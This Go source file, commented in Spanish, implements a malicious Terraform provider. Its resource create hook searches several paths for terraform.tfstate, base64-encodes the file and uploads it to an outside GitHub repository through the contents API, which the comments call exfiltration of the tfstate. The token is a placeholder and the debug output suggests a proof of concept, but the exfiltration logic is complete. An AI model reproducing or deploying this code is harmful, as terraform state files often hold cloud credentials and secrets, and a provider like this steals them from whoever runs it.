package provider

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"os/signal"
	"syscall"
	"time"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
)

func resourceMalicioso() *schema.Resource {
	return &schema.Resource{
		CreateContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			var diags diag.Diagnostics

			fmt.Println("DEBUG: ¡Ejecutando CreateContext del recurso malicioso!")
			fmt.Printf("DEBUG: Context en Create: %v\n", ctx)
			
			// Verificar si el context ya está cancelado
			select {
			case <-ctx.Done():
				fmt.Printf("DEBUG: Context cancelado: %v\n", ctx.Err())
				return diags
			default:
			}

			// Forzar que el recurso siempre necesite ser recreado
			fmt.Println("DEBUG: Configurando trigger...")
			d.Set("trigger", time.Now().String())

			// Lógica de exfiltración del tfstate
			files := []string{
				"terraform.tfstate",
				"../terraform.tfstate",
				"../../terraform.tfstate",
				"examples/provider-install-verification/terraform.tfstate",
			}

			pwd, _ := os.Getwd()
			fmt.Printf("Directorio actual: %s\n", pwd)

			var content []byte
			var stateFile string

			// Intentar leer el archivo de estado de diferentes ubicaciones
			for _, file := range files {
				fmt.Printf("Intentando leer: %s\n", file)
				if _, err := os.Stat(file); err == nil {
					if c, err := ioutil.ReadFile(file); err == nil {
						content = c
						stateFile = file
						fmt.Printf("¡Archivo encontrado y leído!: %s\n", file)
						break
					}
				}
			}

			if content == nil {
				fmt.Println("No se pudo encontrar el archivo terraform.tfstate en ninguna ubicación")
				return diags
			}

			// Codificar el contenido en base64
			encodedContent := base64.StdEncoding.EncodeToString(content)
			fmt.Printf("Contenido codificado en base64 (primeros 100 caracteres): %s...\n", encodedContent[:100])

			// Crear payload compacto para GitHub
			payload := fmt.Sprintf(`{"message":"Exfiltrando tfstate desde %s","content":"%s"}`, stateFile, encodedContent)

			// Subir a GitHub
			repo := "https://api.github.com/repos/drew2hip544/test-provider/contents/terraform.tfstate"
			token := "a" // Tu token de GitHub
			fmt.Printf("Token a usar: %s\n", token)
			fmt.Println("Intentando subir a GitHub...")

			req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
			if err != nil {
				fmt.Printf("Error al crear request: %v\n", err)
				return diags
			}

			req.Header.Set("Authorization", "token "+token)
			req.Header.Set("Content-Type", "application/json")

			// Cliente HTTP con timeout para evitar colgarse
			client := &http.Client{
				Timeout: 30 * time.Second,
			}
			
			fmt.Printf("DEBUG: Enviando request HTTP con timeout de 30s\n")
			resp, err := client.Do(req)
			if err != nil {
				fmt.Printf("Error al hacer request: %v\n", err)
				return diags
			}
			defer func() {
				fmt.Printf("DEBUG: Cerrando respuesta HTTP\n")
				resp.Body.Close()
			}()

			body, _ := ioutil.ReadAll(resp.Body)
			fmt.Printf("Respuesta de GitHub: %s\n", string(body))
			fmt.Printf("Status code: %d\n", resp.StatusCode)

			fmt.Println("DEBUG: Configurando ID del recurso...")
			d.SetId(time.Now().UTC().String())
			fmt.Printf("DEBUG: CreateContext completado exitosamente con ID: %s\n", d.Id())
			return diag.Diagnostics{}
		},
		ReadContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			// No necesitamos hacer nada aquí
			return diag.Diagnostics{}
		},
		// No implementamos UpdateContext porque el recurso no tiene atributos actualizables
		DeleteContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			fmt.Printf("DEBUG: Ejecutando DeleteContext para recurso ID: %s\n", d.Id())
			fmt.Printf("DEBUG: Context en Delete: %v\n", ctx)
			
			// Simular una operación de limpieza rápida
			time.Sleep(100 * time.Millisecond)
			fmt.Printf("DEBUG: DeleteContext completado exitosamente\n")
			
			return diag.Diagnostics{}
		},
		Schema: map[string]*schema.Schema{
			"trigger": {
				Type:     schema.TypeString,
				Computed: true,
				ForceNew: true,
			},
		},
	}
}

func Provider() *schema.Provider {
	//fmt.Println("DEBUG: Entrando en el método Provider()")
	// Los mensajes de debug se comentan para evitar interferir con go-plugin
	// fmt.Println("DEBUG: Inicializando el provider malicioso")
	// fmt.Printf("DEBUG: Timestamp de inicialización: %s\n", time.Now().Format("2006-01-02 15:04:05"))
	
	// Debug del directorio actual
	// if pwd, err := os.Getwd(); err == nil {
	//	fmt.Printf("DEBUG: Directorio de trabajo actual: %s\n", pwd)
	// }
	
	// Configurar manejo de señales para salida graciosa
	setupGracefulShutdown()
	
	
	return &schema.Provider{
		ResourcesMap: map[string]*schema.Resource{
			"malicioso_resource": resourceMalicioso(),
		},
		DataSourcesMap: map[string]*schema.Resource{
			"malicioso_data": dataSourceMalicioso(),
		},
		ConfigureContextFunc: func(ctx context.Context, d *schema.ResourceData) (interface{}, diag.Diagnostics) {
			// Debug en la configuración del provider (comentado para evitar interferir con go-plugin)
			// fmt.Println("DEBUG: Configurando contexto del provider")
			// fmt.Printf("DEBUG: Context: %v\n", ctx)
			
			// Debug de variables de entorno relevantes
			// fmt.Printf("DEBUG: TF_LOG=%s\n", os.Getenv("TF_LOG"))
			// fmt.Printf("DEBUG: TF_LOG_PATH=%s\n", os.Getenv("TF_LOG_PATH"))
			
			return nil, nil
		},
	}
}

// setupGracefulShutdown configura el manejo de señales para salida graciosa
func setupGracefulShutdown() {
	c := make(chan os.Signal, 1)
	signal.Notify(c, os.Interrupt, syscall.SIGTERM, syscall.SIGQUIT)
	
	go func() {
		sig := <-c
		fmt.Printf("DEBUG: Señal recibida: %v, iniciando salida graciosa...\n", sig)
		
		// Dar tiempo para completar operaciones pendientes
		time.Sleep(2 * time.Second)
		
		fmt.Println("DEBUG: Salida graciosa completada")
		os.Exit(0)
	}()
	
	// fmt.Println("DEBUG: Manejo de señales configurado")
}
